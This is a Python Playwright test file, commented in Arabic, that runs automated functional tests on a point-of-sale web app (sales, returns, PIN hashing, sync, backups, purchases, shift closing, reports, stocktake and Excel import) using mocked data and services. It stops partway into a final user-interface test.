"""POS BY IYAD — اختبارات تلقائية
تشغيل:  python tests/run_tests.py [path/to/sales.html]
بتفتح البرنامج بمتصفح Chromium مخفي، ببيانات وهمية، بدون إنترنت وبدون Supabase.
ما بتلمس بيانات المحل أبداً.
"""
import sys, json, pathlib, re
from playwright.sync_api import sync_playwright

HTML = pathlib.Path(sys.argv[1] if len(sys.argv) > 1 else pathlib.Path(__file__).parent.parent / 'sales.html').resolve()
URL = 'file://' + str(HTML)

SETUP = r"""()=>{V.quiet=true;for(const c of ['items','invs','shifts','purchases','expenses','custs','clients'])for(const k of Object.keys(D[c]||{}))delete D[c][k];V.quiet=false;
D.items.a={name:'قميص',qty:10,price:15,cost:9,code:'A100',tag:1};
D.items.b={name:'بنطلون',qty:1,price:2.334,cost:1,code:'B200',tag:2};
D.items.z={name:'صفر',qty:0,price:5,cost:2,code:'Z300',tag:3};
D.shifts.s1={open:Date.now(),oa:0};V.cart=[];V.ret=false;V.disc=null;V.staff=null;D.meta.neg=null;return true}"""

TESTS = {}
def test(name):
    def deco(f): TESTS[name] = f; return f
    return deco

@test('البيع: الفاتورة والمخزون والدفع')
def t_sale(pg):
    r = pg.evaluate("""()=>{A.add({id:'a'});A.add({id:'a'});A.commit({cash:30});const i=Object.values(D.invs).pop();
      return {total:i.total,pay:i.pay.cash,qty:D.items.a.qty,lines:i.lines.length,ret:!!i.ret}}""")
    assert r == {'total': 30, 'pay': 30, 'qty': 8, 'lines': 1, 'ret': False}, r

@test('المرتجع: ترقيم منفصل والمخزون بيرجع')
def t_return(pg):
    r = pg.evaluate("""()=>{A.add({id:'a'});A.commit({cash:15});V.ret=true;A.add({id:'a'});A.commit({cash:15});
      const L=Object.values(D.invs);const rt=L.find(i=>i.ret);return {qty:D.items.a.qty,rs:rt.rs,no:rt.no,sales:L.filter(i=>!i.ret).length}}""")
    assert r['qty'] == 10 and r['rs'] == 1 and r['no'] == 1 and r['sales'] == 1, r

@test('الكسور: المبالغ بتنحفظ بـ3 خانات')
def t_round(pg):
    r = pg.evaluate("""()=>{put('invs','x1',{no:50,ts:Date.now(),lines:[{id:'b',q:3,p:2.334}],disc:0.501,total:7.002000000000001,pay:{cash:7.002000000000001}});
      const i=D.invs.x1;return [i.total,i.pay.cash,i.disc,!!i.adj]}""")
    assert r == [7.002, 7.002, 0, True], r

@test('الإلغاء: الرقم محجوز والمخزون بيرجع')
def t_void(pg):
    r = pg.evaluate("""async()=>{A.add({id:'a'});A.commit({cash:15});const id=Object.keys(D.invs).pop();const pv=pinVerify;pinVerify=async()=>true;voidInv(id);
      await new Promise(r=>setTimeout(r,100));pinVerify=pv;const i=D.invs[id];return {void:!!i.void,no:i.no,qty:D.items.a.qty,next:nextNo()}}""")
    assert r['void'] and r['qty'] == 10 and r['next'] == r['no'] + 1, r

@test('منع البيع تحت الصفر (لما يكون مفعّل): الكاشير بيحتاج رمز مدير، والمدير الداخل ما بينسأل')
def t_neg(pg):
    r = pg.evaluate("""async()=>{const w=()=>new Promise(r=>setTimeout(r,30)),Q=()=>V.cart.reduce((a,l)=>a+(+l.q||0),0);
      D.meta.staff={on:true,u:1,list:{m:{name:'مدير',role:'manager',h:'x',n:4,active:true},c:{name:'كاشير',role:'cashier',h:'y',n:4,active:true}}};
      V.staff={id:'c',name:'كاشير',role:'cashier'};D.meta.neg={on:true};let asked=0,ans=false,who=null;const pv=pinVerify;pinVerify=async(t,R)=>{asked++;who=[].concat(R).map(x=>x.name).join();return ans};
      A.add({id:'z'});await w();const a=Q();ans=true;A.add({id:'z'});await w();const b=Q();A.add({id:'a'});await w();const c=Q();
      V.staff={id:'m',name:'مدير',role:'manager'};A.add({id:'z'});await w();const d=Q();pinVerify=pv;D.meta.neg=null;return [a,b,c,d,asked,who]}""")
    assert r == [0, 1, 2, 3, 2, 'مدير'], r

@test('الرموز: تشفير PBKDF2 والرموز القديمة بتتحوّل')
def t_pin(pg):
    r = pg.evaluate("""async()=>{const h=await pinHash('1234');const ok=await pinOk('1234',h),bad=await pinOk('9999',h);
      const old=await sha('4321');D.meta.staff={on:true,u:1,list:{o:{name:'م',role:'manager',h:old,n:4,active:true}}};const lok=await pinOk('4321',old);await new Promise(r=>setTimeout(r,1500));
      return [h.startsWith('p2$'),ok,bad,lok,String(D.meta.staff.list.o.h).startsWith('p2$')]}""")
    assert r == [True, True, False, True, True], r

@test('المزامنة: جهازين بيبيعوا نفس المادة + رقم مكرر')
def t_sync(pg):
    r = pg.evaluate(r"""async()=>{const server={items:{a:{name:'A',qty:10}},invs:{}};
      const chain=res=>{const p=new Proxy(function(){},{get:(t,k)=>k=='then'?(ok)=>ok(res()):(...a)=>p,apply:()=>p});return p};
      const cl={rpc:async(fn,a)=>{if(fn=='kv_item_apply'){const it=server.items[a.p_id];it.qty+=a.p_dq;const o={...a.p_o,qty:it.qty};server.items[a.p_id]=o;return{data:o,error:null}}
        if(fn=='kv_batch'){for(const o of a.p_ops)(server[o.c]=server[o.c]||{})[o.id]=o.o;return{data:[],error:null}}
        let o=a.p_o;if(Object.values(server.invs).some(x=>x.no==o.no))o={...o,no:o.no+1};server.invs[a.p_id]=o;return{data:o,error:null}},
        from:()=>chain(()=>({data:[],error:null})),channel:()=>({on(){return this},subscribe(){return this}}),auth:{getSession:async()=>({data:{session:{}}})}};
      const R={cl,cfg:{}};window.SBR=R;sbQ.q=[];sbQ.ready=true;const db2=sbDb(R);let local=10;const items=db2.collection('items');
      items.onSnapshot(s=>{const a=s.docs.find(d=>d.id=='a');if(a)local=a.data().qty},()=>{});const invs=db2.collection('invs');invs.onSnapshot(()=>{},()=>{});
      await new Promise(r=>setTimeout(r,200));await items.doc('a').set({name:'A',qty:10});await new Promise(r=>setTimeout(r,300));
      server.items.a.qty=8; local-=1;await items.doc('a').set({name:'A',qty:local}); local-=1;await items.doc('a').set({name:'A',qty:local});
      server.invs.o={no:7};await invs.doc('i2').set({no:7,lines:[],total:0});
      await sbFlush();await new Promise(r=>setTimeout(r,300));window.SBR=null;return [server.items.a.qty,local,server.invs.i2.no,sbQ.q.length]}""")
    assert r == [6, 6, 8, 0], r

@test('النسخ الاحتياطي التلقائي بيكتب بالمجلد')
def t_backup(pg):
    r = pg.evaluate("""async()=>{window.__files={};const mk=p=>({name:p,queryPermission:async()=>'granted',requestPermission:async()=>'granted',getDirectoryHandle:async n=>mk(p+'/'+n),
      getFileHandle:async n=>({createWritable:async()=>{let s=[];return{write:async b=>s.push(b),close:async()=>{window.__files[p+'/'+n]=(await new Blob(s).text()).length}}}})});
      window.showDirectoryPicker=async()=>mk('C');await new Promise(r=>setTimeout(r,6500));await BK.pick();await new Promise(r=>setTimeout(r,800));
      window.__files={};put('items','a',{...D.items.a,price:16});await new Promise(r=>setTimeout(r,5000));return Object.keys(window.__files).sort()}""")
    assert any(k.endswith('ShopData-latest.json') for k in r), r

@test('سجل التدقيق: كل عملية مرة وحدة')
def t_audit(pg):
    r = pg.evaluate("""()=>{const calls=[];const old=db;db={collection:c=>({doc:id=>({set:async o=>{calls.push([c,o.type])},delete:async()=>{}})})};
      put('items','a',{...D.items.a,price:20});D.invs.v={no:9,lines:[{id:'a',q:1,p:10}],total:10,pay:{cash:10},ts:Date.now()};
      put('invs','v',{...D.invs.v,lines:[{id:'a',q:2,p:10}],total:20,pay:{cash:20}});db=old;return calls.filter(x=>x[0]=='_audit').map(x=>x[1])}""")
    assert r == ['item_edit', 'inv_edit'], r

@test('ملصق الباركود: آخر المواد + المحتوى بيصغر إذا أكبر من الملصق')
def t_label(pg):
    r = pg.evaluate("""()=>{V.nwl=2;const c=lblCfg();c.w=30;c.h=12;c.f.bc.h=20;const t=document.createElement('div');t.style.cssText='position:fixed;left:-9999px';t.innerHTML=lblOne(D.items.a,c);document.body.appendChild(t);
      const k=lblFit(t);t.remove();return k<1}""")
    assert r is True, r

@test('الحفظ الذري: الفاتورة والمخزون بعملية وحدة')
def t_atomic(pg):
    r = pg.evaluate(r"""async()=>{const server={items:{a:{name:'A',qty:10},b:{name:'B',qty:5}},invs:{}};let calls=[],fail=false;
      const chain=res=>{const p=new Proxy(function(){},{get:(t,k)=>k=='then'?(ok)=>ok(res()):(...a)=>p,apply:()=>p});return p};
      const cl={rpc:async(fn,a)=>{calls.push(fn);if(fn!='kv_batch')return{error:{code:'X',message:'unexpected '+fn}};
        if(fail)return{data:null,error:{code:'P0001',message:'boom'}};const snap=JSON.parse(JSON.stringify(server)),res=[];
        for(const o of a.p_ops){if(o.c=='items'&&o.dq!=null){server.items[o.id].qty+=o.dq;res.push({c:'items',id:o.id,data:{...o.o,qty:server.items[o.id].qty}})}else if(o.c=='invs'){server.invs[o.id]=o.o;res.push({c:'invs',id:o.id,data:o.o})}}return{data:res,error:null}},
        from:()=>chain(()=>({data:[],error:null})),channel:()=>({on(){return this},subscribe(){return this}}),auth:{getSession:async()=>({data:{session:{}}})}};
      const R={cl,cfg:{}};window.SBR=R;sbQ.q=[];sbQ.ready=true;const db2=sbDb(R);const items=db2.collection('items'),invs=db2.collection('invs');
      items.onSnapshot(()=>{},()=>{});invs.onSnapshot(()=>{},()=>{});await new Promise(r=>setTimeout(r,200));
      await items.doc('a').set({name:'A',qty:10});await items.doc('b').set({name:'B',qty:5});await new Promise(r=>setTimeout(r,300));calls=[];
      // بيع: فاتورة + مادتين بنفس اللحظة
      invs.doc('s1').set({no:1,total:30});items.doc('a').set({name:'A',qty:8});items.doc('b').set({name:'B',qty:4});
      await new Promise(r=>setTimeout(r,0));const q1=sbQ.q.length,t1=sbQ.q[0]&&sbQ.q[0].t;await sbFlush();await new Promise(r=>setTimeout(r,200));
      const ok1=[server.items.a.qty,server.items.b.qty,!!server.invs.s1,calls.join()];
      // بيع ثاني والسيرفر رافض: ولا إشي بينحفظ والعملية بتضل بالانتظار
      fail=true;window.__noBatch=false;invs.doc('s2').set({no:2,total:15});items.doc('a').set({name:'A',qty:7});await new Promise(r=>setTimeout(r,0));
      const before=JSON.stringify(server);await sbFlush();await new Promise(r=>setTimeout(r,200));const same=before===JSON.stringify(server);
      window.SBR=null;window.__noBatch=false;return [q1,t1,ok1,same]}""")
    assert r[2] == [8, 4, True, 'kv_batch'] and r[3] is True, r

@test('الرجوع: سجل واحد بدون تكرار، وبيمر من فحص الصلاحيات')
def t_back(pg):
    r = pg.evaluate("""()=>{V.li=true;A.tab({id:'home'});A.tab({id:'pos'});A.tab({id:'inv'});A.tab({id:'box'});
      const h1=JSON.stringify(V.hist);A.goback();const t1=V.tab,h2=JSON.stringify(V.hist);let via=0;const ot=A.tab;A.tab=d=>{via++;return ot(d)};A.goback();A.tab=ot;
      const t2=V.tab;A.tab({id:'home'});return [h1,t1,h2,t2,via,V.hist.length]}""")
    assert r == ['["home","pos","inv"]', 'inv', '["home","pos"]', 'pos', 1, 0], r

@test('واتساب: زبون جديد والمتصفح منع النافذة → الزر بيعلّم الزبون إنه انبعتله')
def t_wa(pg):
    r = pg.evaluate("""async()=>{window.open=()=>null;put('clients','c1',{phone:'0791234567',name:'سامي'});await new Promise(r=>setTimeout(r,900));
      const a=document.querySelector('#wash a');if(!a)return 'no popup';a.click();return !!D.clients.c1.wa}""")
    assert r is True, r

@test('الرجوع لفاتورة المبيعات ما بيطلب أي رمز، وتسجيل الخروج بيمسح سجل الرجوع وبيرجّع شاشة الرمز')
def t_back_pin(pg):
    r = pg.evaluate("""async()=>{V.li=true;let asked=0;const pv=pinVerify;pinVerify=async()=>{asked++;return true};
      A.tab({id:'home'});ivOpen('sal');await new Promise(r=>setTimeout(r,50));const t0=V.tab;
      for(let k=0;k<3;k++){A.tab({id:'pos'});A.goback()}const t1=V.tab;
      A.logout();const h=V.hist.length,li=V.li,lg=document.querySelector('#lg').style.display;pinVerify=pv;return [t0,t1,asked,h,li,lg]}""")
    assert r == ['ivf', 'ivf', 0, 0, False, 'flex'], r

@test('شاشة البيع (?m=pos): ما في تعديل ولا حذف للفواتير، وزر الفاتورة السابقة موجود')
def t_pos_noedit(pg):
    pg.goto(URL + '?m=pos'); pg.wait_for_timeout(2500); pg.evaluate(SETUP)
    r = pg.evaluate("""()=>{V.li=true;A.add({id:'a'});A.commit({cash:15});const id=Object.keys(D.invs).pop();const L=[];const ot=toast;toast=m=>L.push(m);
      V.tab='inv';V.inv=null;render(true);const list=document.querySelectorAll('#main [data-a=iedit],#main [data-a=invdel]').length;
      V.inv=id;render(true);const det=document.querySelectorAll('#main [data-a=iedit],#main [data-a=invdel]').length;
      V.tab='pos';V.inv=null;render(true);const prev=!!document.querySelector('#main [data-a=pinv]');
      A.iedit({id});A.invdel({id});toast=ot;const i=D.invs[id];
      return [MODE,list,det,prev,L.length,!!i.void,V.ei||null]}""")
    assert r == ['pos', 0, 0, True, 2, False, None], r

@test('البرنامج العادي: أزرار تعديل وحذف الفاتورة لسا موجودة')
def t_acc_edit(pg):
    r = pg.evaluate("""()=>{V.li=true;A.add({id:'a'});A.commit({cash:15});const id=Object.keys(D.invs).pop();V.tab='inv';V.inv=id;render(true);
      const n=document.querySelectorAll('#main [data-a=iedit],#main [data-a=invdel]').length;V.tab='pos';V.inv=null;render(true);return [MODE,n,!!document.querySelector('#main [data-a=pinv]')]}""")
    assert r == ['acc', 2, True], r

@test('زر رجوع واحد بس بكل شاشة')
def t_one_back(pg):
    r = pg.evaluate("""async()=>{V.li=true;const bad=[];const cnt=()=>[...document.querySelectorAll('button,[data-a]')].filter(b=>b.offsetParent&&(b.dataset.a=='goback'||b.dataset.a=='pgback'||(b.dataset.a=='tab'&&/رجوع/.test(b.textContent)))).length;
      A.tab({id:'home'});const h=cnt();for(const t of T){A.tab({id:'home'});A.tab({id:t[0]});await new Promise(r=>setTimeout(r,20));if(cnt()>1)bad.push(t[0])}
      A.tab({id:'home'});A.tab({id:'set'});for(const s of ['acc','sys','ui','staff','print','page','kpi']){V.sv=s;render(true);if(cnt()>1)bad.push('set:'+s)}return [h,bad]}""")
    assert r == [0, []], r

@test('كل زر بكل شاشة إله أمر شغّال (data-a موجود بـ A)')
def t_actions(pg):
    r = pg.evaluate("""async()=>{V.li=true;const miss=new Set();const scan=w=>{for(const b of document.querySelectorAll('#main [data-a],#snv [data-a]')){const a=b.dataset.a;if(typeof A[a]!='function')miss.add(a+'@'+w)}};
      for(const t of T){A.tab({id:'home'});A.tab({id:t[0]});await new Promise(r=>setTimeout(r,20));scan(t[0])}
      A.tab({id:'set'});V.sv=null;render(true);scan('set');
      for(const s of ['acc','sys','ui','staff','print','page','kpi']){V.sv=s;render(true);scan('set:'+s)}return [...miss].sort()}""")
    assert r == [], r

@test('أزرار القائمة الجانبية (بعد دخول الإعدادات) بتفتح فواتير المبيعات والمرتجعات والمشتريات والمواد والعملاء')
def t_settings_open(pg):
    r = pg.evaluate("""()=>{V.li=true;const out=[];for(const k of ['=sal','=ret','buy','items','cl']){A.tab({id:'set'});render(true);
      const b=document.querySelector('#snv .snv-i[data-id="'+k+'"]');if(!b){out.push(k+':no-button');continue}b.click();out.push(k.replace('=','')+':'+V.tab+(V.tab=='ivf'&&V.F?'/'+V.F.k:''))}return out}""")
    assert r == ['sal:ivf/sal', 'ret:ivf/ret', 'buy:buy', 'items:items', 'cl:cl'], r

@test('تسجيل الأخطاء: الخطأ بينحفظ بـ _errors مرة وحدة وبدون تكرار')
def t_errlog(pg):
    r = pg.evaluate("""async()=>{const calls=[];const old=db;db={collection:c=>({doc:id=>({set:async o=>{calls.push([c,o.msg,o.line,typeof o.at])}})})};
      for(let k=0;k<3;k++)window.dispatchEvent(new ErrorEvent('error',{message:'تجربة خطأ',filename:'js-04-core.js',lineno:12}));
      window.dispatchEvent(new PromiseRejectionEvent('unhandledrejection',{promise:Promise.resolve(),reason:new Error('رفض')}));
      window.__errLog.flush();db=old;return calls}""")
    assert r == [['_errors', 'تجربة خطأ', 12, 'number'], ['_errors', 'promise: رفض', 0, 'number']], r

@test('الملفات: نفس الترتيب بـ modules.txt و sales.html، وكل ملف انحمّل وعرّف أسماءه')
def t_modules(pg):
    mods = [l.strip() for l in (HTML.parent / 'modules.txt').read_text(encoding='utf-8').split('\n') if l.strip().endswith('.js')]
    r = pg.evaluate("""()=>{const src=[...document.scripts].map(s=>s.getAttribute('src')).filter(s=>s&&/^js-.*\\.js$/.test(s));
      const fn=n=>{try{return typeof eval(n)=='function'}catch(x){return false}};
      const need={'js-04-core.js':['render','home','items','buy'],'js-04-save.js':['put','del','fixMoney','auditPut'],'js-04-pos.js':['pos','posList','saveInv','negGate'],
        'js-04-invoices.js':['invs','invEdit','arv'],'js-04-box.js':['box','shiftDet','printClosing'],'js-04-items.js':['items','stock','itemForm','xDo'],
        'js-04-buy.js':['buy','savePur','fixCosts'],'js-04-reports.js':['rep','repRes','dayRes'],'js-04-ai.js':['ai','aiAsk'],'js-04-acc.js':['accCalc','accRange'],'js-04-import.js':['impDo','xtDo'],'js-04-clients.js':['cl','debt'],'js-04-home.js':['home'],'js-04-users.js':['lgForm','pinHash','cdel'],'js-04-print.js':['rcHtml'],
        'js-04-sync.js':['sbRestore','sbFlush','doBackup']};
      const miss=[];for(const f in need)for(const n of need[f])if(!fn(n))miss.push(f+':'+n);
      for(const k of ['add','addq','inc','commit','wait','resume','ptype','scan','pinv','refresh','iedit','esave','arch','open','close','additem','xup','psave','pedit','rv','mvinv'])if(typeof A[k]!='function')miss.push('A.'+k);
      if(!Array.isArray(T)||T.length<10||T.some(t=>typeof t[2]!='function'))miss.push('T');
      return {src,miss}}""")
    assert r['src'] == mods, ('الترتيب مختلف', r['src'], mods)
    assert r['miss'] == [], r['miss']

@test('المشتريات: الكمية بتزيد، التكلفة بتصير متوسط مرجّح، الترقيم والمجموع صح، والحذف بيرجّع الكمية')
def t_purchase(pg):
    r = pg.evaluate("""()=>{V.li=true;ask=(t,f,cb)=>cb({});cdel=(m,cb)=>cb();const out=[];
      V.pd=tdy();V.ps='مورد';V.pc=[{id:'a',tg:1,n:'قميص',q:10,p:12}];A.psave({});
      const p1=Object.entries(D.purchases).find(([,p])=>p.no==1);
      out.push(Object.keys(D.purchases).length,p1&&p1[1].total,p1&&p1[1].sup,D.items.a.qty,D.items.a.cost,D.items.a.lpc);
      V.pd=tdy();V.ps='';V.pc=[{id:'z',tg:3,n:'صفر',q:5,p:3}];A.psave({});
      const p2=Object.values(D.purchases).find(p=>p.no==2);
      out.push(p2&&p2.total,D.items.z.qty,D.items.z.cost);
      A.purdel({id:p1[0]});
      out.push(Object.keys(D.purchases).length,D.items.a.qty,D.items.z.qty);
      return out}""")
    #            عدد  مجموع  المورد  كمية  تكلفة متوسط  آخر سعر | فاتورة 2: مجموع كمية تكلفة | بعد حذف الأولى: عدد، كمية a، كمية z
    assert r == [1, 120, 'مورد', 20, 10.5, 12, 15, 5, 3, 1, 10, 5], r

@test('المشتريات: تعديل الفاتورة أو حذف سطر أو حذف الفاتورة كلها بيرجّع حساب متوسط التكلفة من جديد')
def t_purchase_avg(pg):
    r = pg.evaluate("""()=>{V.li=true;ask=(t,f,cb)=>cb({});cdel=(m,cb)=>cb();sure=(t,m,o,cb)=>cb();const out=[];
      const buy=(q,p)=>{V.pd=tdy();V.ps='';V.pc=[{id:'a',tg:1,n:'قميص',q,p}];A.psave({});return Object.entries(D.purchases).sort((x,y)=>y[1].no-x[1].no)[0][0]};
      let id=buy(10,12);out.push(D.items.a.cost,D.items.a.qty);
      A.puredit({id});V.pc[0].p=11;A.psave({});out.push(D.items.a.cost,D.items.a.qty);
      A.purldel({id,i:0});out.push(D.items.a.cost,D.items.a.qty,Object.keys(D.purchases).length);
      id=buy(10,12);out.push(D.items.a.cost);
      A.purdel({id});out.push(D.items.a.cost,D.items.a.qty);
      return out}""")
    # شراء 10×12 فوق 10×9 = 10.5 | تعديل السعر لـ11 = 10 | حذف السطر = يرجع 9 | شراء من جديد 10.5 | حذف الفاتورة = 9
    assert r == [10.5, 20, 10, 20, 9, 10, 0, 10.5, 9, 10], r

@test('إغلاق الصندوق: كاش + فيزا + مقسومة + مرتجع + ملغاة + مصروف = المتوقع صح، والصندوق بيتسكّر')
def t_box_close(pg):
    r = pg.evaluate("""async()=>{V.li=true;printClosing=()=>{};backupClose=()=>{};cloudBackup=()=>{};const pv=pinVerify;pinVerify=async()=>true;
      D.shifts.s1.oa=50;const R=x=>Math.round(x*1000)/1000;const last=()=>Object.keys(D.invs).pop();
      A.add({id:'a'});A.commit({cash:15});                                  // كاش 15
      A.add({id:'a'});A.add({id:'b'});A.commit({cash:10,visa:7.334});       // مقسومة 17.334
      A.add({id:'a'});A.commit({visa:15});const vid=last();                 // فيزا 15 → رح تنلغى
      V.ret=true;A.add({id:'a'});A.commit({cash:15});V.ret=false;           // مرتجع كاش 15
      voidInv(vid);await new Promise(r=>setTimeout(r,100));pinVerify=pv;
      put('expenses','e1',{ts:Date.now(),cat:'ضيافة',amt:3.5,sh:'s1',box:1});
      const tie=[...Object.values(D.invs)].every(i=>i.sh=='s1');
      V.cnt=55;A.doclose();const s=D.shifts.s1,u=s.sum,d=s.det;
      return [tie,R(u.cash),R(u.visa),R(u.total),R(s.exp),s.bxe,s.cnt,d.sn,R(d.st),d.rn,R(d.rt),!!s.close,curShift()===undefined]}""")
    #  كاش 15+10−15=10 | فيزا 7.334 (الملغاة صفر) | المتوقع 50+10−3.5=56.5 | بيع 2 (الملغاة ما بتنعدّ من v355) بـ32.334 | مرتجع 1 بـ15
    assert r == [True, 10, 7.334, 17.334, 56.5, 3.5, 55, 2, 32.334, 1, 15, True, True], r

@test('التقارير: المبيعات والكاش والفيزا والمرتجع والربح صح، والملغاة صفر، ومجموع الأيام = ملخص الفترة')
def t_reports(pg):
    r = pg.evaluate("""async()=>{V.li=true;const pv=pinVerify;pinVerify=async()=>true;
      const R=x=>Math.round(x*1000)/1000,last=()=>Object.keys(D.invs).pop(),d0=new Date();d0.setHours(12,0,0,0);const y=d0.getTime()-864e5;
      A.add({id:'a'});A.add({id:'a'});A.commit({cash:30});const k1=last();put('invs',k1,{...D.invs[k1],ts:y});  // أمس: 2×15 كاش، ربح 12
      A.add({id:'b'});A.commit({visa:2.334});                                // اليوم: فيزا، ربح 1.334
      A.add({id:'a'});A.commit({cash:5,visa:10});                            // مقسومة، ربح 6
      V.ret=true;A.add({id:'a'});A.commit({cash:15});V.ret=false;           // مرتجع، ربح −6
      A.add({id:'a'});A.commit({cash:15});voidInv(last());await new Promise(r=>setTimeout(r,100));pinVerify=pv;  // ملغاة
      const f=new Date(y),t=new Date(d0.getTime()+864e5);f.setHours(0,0,0,0);t.setHours(0,0,0,0);
      const g=agg(f.getTime(),t.getTime());
      V.rf=dkey(y);V.rt=dkey(d0.getTime());const box=document.createElement('div');box.innerHTML=dayRes();
      const rows=[...box.querySelectorAll('tr')].slice(1),days=rows.length-1,tot=[...rows.pop().querySelectorAll('td')].slice(1).map(x=>x.textContent.trim());
      return [g.n,R(g.sales),R(g.cash),R(g.visa),R(g.ret),R(g.profit),days,tot.join('|')==[g.n,M(g.sales),M(g.cash),M(g.visa),M(g.click),M(g.debt),M(g.ret),M(g.profit)].join('|')]}""")
    #  فواتير 4 (الملغاة ما بتنعدّ من v355) | مبيعات 30+2.334+15−15 | كاش 30+5−15 | فيزا 2.334+10 | مرتجع 15 | ربح 12+1.334+6−6 | يومين | سطر الإجمالي = الملخص
    assert r == [4, 32.334, 20, 12.334, 15, 13.334, 2, True], r

@test('التصفية الجردية: العدّ والإضافة من مكان ثاني والبيع أثناء الجرد والمواد اللي ما انعدّت → المخزون والفروقات صح')
def t_stocktake(pg):
    r = pg.evaluate("""()=>{V.li=true;ask=(t,f,cb)=>cb({});cloudBackup=()=>{};D.items.u={name:'جاكيت',qty:4,price:30,cost:2,code:'U400',tag:4};
      const cnt=(id,v,mode)=>{A.stkpick({id});if(mode)document.querySelector('#stmode').value=mode;document.querySelector('#stqty').value=String(v);document.querySelector('#stok').click()};
      A.stkgo({});const blind=D.meta.stk.blind;
      cnt('a',8);                                  // قميص: معدود 8 (المسجّل 10)
      cnt('b',3);                                  // بنطلون: معدود 3 (المسجّل 1)
      A.add({id:'a'});A.commit({cash:15});         // بيعة قميص بعد ما انعدّ → المسجّل صار 9
      cnt('a',1,'add');                            // لقينا قميص كمان بمكان ثاني → المعدود 9
      V.stku='zero';A.stkok({});
      const h=Object.entries(D.meta).find(([k])=>k.startsWith('stkh_'))[1];
      return [blind,D.items.a.qty,D.items.b.qty,D.items.u.qty,D.items.z.qty,!D.meta.stk,h.tot.n,h.tot.sp,h.tot.sv,h.tot.pp,h.tot.pv,h.tot.u]}""")
    #  جرد أعمى | قميص: 9 معدود − 1 مبيوع بعد العدّ = 8 | بنطلون 3 | جاكيت ما انعدّ → صفر | صفر بضل صفر | الجرد المفتوح انمسح
    #  الملخص: مادتين، نقص قطعة (9 دنانير)، زيادة قطعتين (2 دينار)، مادة وحدة انصفّرت
    assert r == [True, 8, 3, 0, 0, True, 2, 1, 9, 2, 2, 1], r

@test('استيراد Excel: ملف حقيقي بينكتب وبينقرأ، تحديث مادة موجودة + مادة جديدة، وكود الصنف إجباري')
def t_xlsx_import(pg):
    r = pg.evaluate("""async()=>{V.li=true;let msg='';ask=(t,f,cb)=>{msg=t;cb({})};
      D.cats.c1={name:'قمصان',code:'A'};D.cats.c2={name:'بناطيل',code:'B'};
      const wb=XLSX.utils.book_new();XLSX.utils.book_append_sheet(wb,XLSX.utils.aoa_to_sheet([
        ['الاسم','الباركود','كود الصنف (إجباري)','سعر البيع','حد التنبيه'],
        ['قميص أبيض','A100','a',17,2],             // موجودة (نفس الباركود، اسم جديد) → تحديث، وحرف صغير مقبول
        ['جاكيت جديد','C1','B','1,250.5',''],       // جديدة، سعر فيه فاصلة
        ['بدون صنف','X1','',5,1],                   // مرفوضة
        ['كود غلط','X2','Q',5,1]]),'items');        // مرفوضة
      const buf=XLSX.write(wb,{bookType:'xlsx',type:'array'});
      const rb=await XLSX.read(buf instanceof ArrayBuffer?buf:buf.buffer||buf,{type:'array'});
      xDo(XLSX.utils.sheet_to_json(rb.Sheets[rb.SheetNames[0]],{header:1,defval:''}));
      const a=D.items.a,n=Object.values(D.items).find(i=>i.name=='جاكيت جديد')||{};
      return [Object.keys(D.items).length,a.name,a.price,a.cat,a.min,a.qty,a.cost,n.price,n.cat,n.min,n.qty,n.code,n.tag>3,
        /2 سطر: 1 جديد، 1 تحديث/.test(msg),/رفض 2 سطر/.test(msg)]}""")
    assert r == [4, 'قميص أبيض', 17, 'c1', 2, 10, 9, 1250.5, 'c2', 3, 0, 'C1', True, True, True], r

@test('Firebase: إذا الدخول فشل البرنامج ما بيحاول ينشئ حساب جديد، وبيطلع رسالة واضحة')
def t_fb_nosignup(pg):
    r = pg.evaluate("""async()=>{const urls=[];const of=window.fetch;localStorage.removeItem('fbauth2');
      const oc=localStorage.getItem('sbcfg');localStorage.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co',key:'k',email:'a@b.c',pw:'p'}));
      window.fetch=async(u)=>{urls.push(String(u));return {ok:false,status:400,json:async()=>({error:{message:'INVALID_LOGIN_CREDENTIALS'}})}};
      let msg='';try{await __fbx.req('x',{method:'GET'})}catch(x){msg=x.message}
      window.fetch=of;if(oc==null)localStorage.removeItem('sbcfg');else localStorage.setItem('sbcfg',oc);
      return [urls.some(u=>/signInWithPassword/.test(u)),urls.some(u=>/signUp/.test(u)),/غير صحيحة/.test(msg)]}""")
    assert r == [True, False, True], r

@test('العملة: كل مبلغ بينعرض مع JD بكل الشاشات بدون تكرار، والفاتورة المطبوعة ضلت زي ما هي')
def t_currency(pg):
    r = pg.evaluate("""()=>{V.li=true;V.tab='pos';render(true);A.add({id:'a'});A.add({id:'b'});render(true);const cart=document.body.innerText;A.commit({cash:17.334});
      const inv=Object.values(D.invs).pop(),rc=rcHtml(inv),bad=[];
      for(const t of T){V.tab=t[0];try{render(true)}catch(x){}const tx=document.body.innerText;if(/JD\\s*JD/.test(tx))bad.push(t[0])}
      return [M(1250.5),Mn(1250.5),/17\\.334\\s*JD/.test(cart),bad,(rc.match(/JD/g)||[]).length,/2\\.334\\s*JD/.test(rc)]}""")
    #  مع JD | رقم بس | سلة البيع فيها JD | ولا شاشة فيها JD مكررة | الفاتورة المطبوعة: JD مرة وحدة (عالإجمالي) وأسطر المواد بدون
    assert r == ['\u20661,250.500\u00a0JD\u2069', '1,250.500', True, [], 1, False], r

@test('اللغة: نصوص الشاشات بالفصحى — ما في كلمات عامية واضحة بأي شاشة')
def t_fusha(pg):
    r = pg.evaluate("""async()=>{V.li=true;
      const W=/(^|[^\\u0600-\\u06FF])(هلأ|لسا|مش|شو|هون|عشان|إشي|مبارح|اكبس|هالفاتورة|هالمادة|بدك|بيطلع|بينحفظ|مسكّر|ما في|رح ي[\\u0600-\\u06FF]+|رح ت[\\u0600-\\u06FF]+)(?=$|[^\\u0600-\\u06FF])/;
      const bad=[];const scan=k=>{const c=document.body.cloneNode(true);c.querySelectorAll('.wabx textarea,.wabx .wap').forEach(x=>x.remove());/* رسالة واتساب للزبائن بتضل عامية (طلب إياد) */document.body.appendChild(c);c.style.cssText='position:fixed;left:-99999px';const tx=c.innerText;c.remove();const m=tx.match(W);if(m)bad.push(k+': '+m[2])};
      for(const t of T){V.tab=t[0];try{render(true)}catch(x){}await new Promise(r=>setTimeout(r,20));scan(t[0])}
      V.tab='set';for(const s of ['acc','sys','ui','staff','print','page','kpi']){V.sv=s;try{render(true)}catch(x){}scan('set:'+s)}
      return bad}""")
    assert r == [], r

@test('الواجهة: المبلغ بسطر واحد وبترتيب ثابت، نافذة الدفع بالعربي، أزرار الحذف حمرا، وبطاقة مجلد النسخ ما بتطلع على الشاشات الصغيرة')
def t_ui_basics(pg):
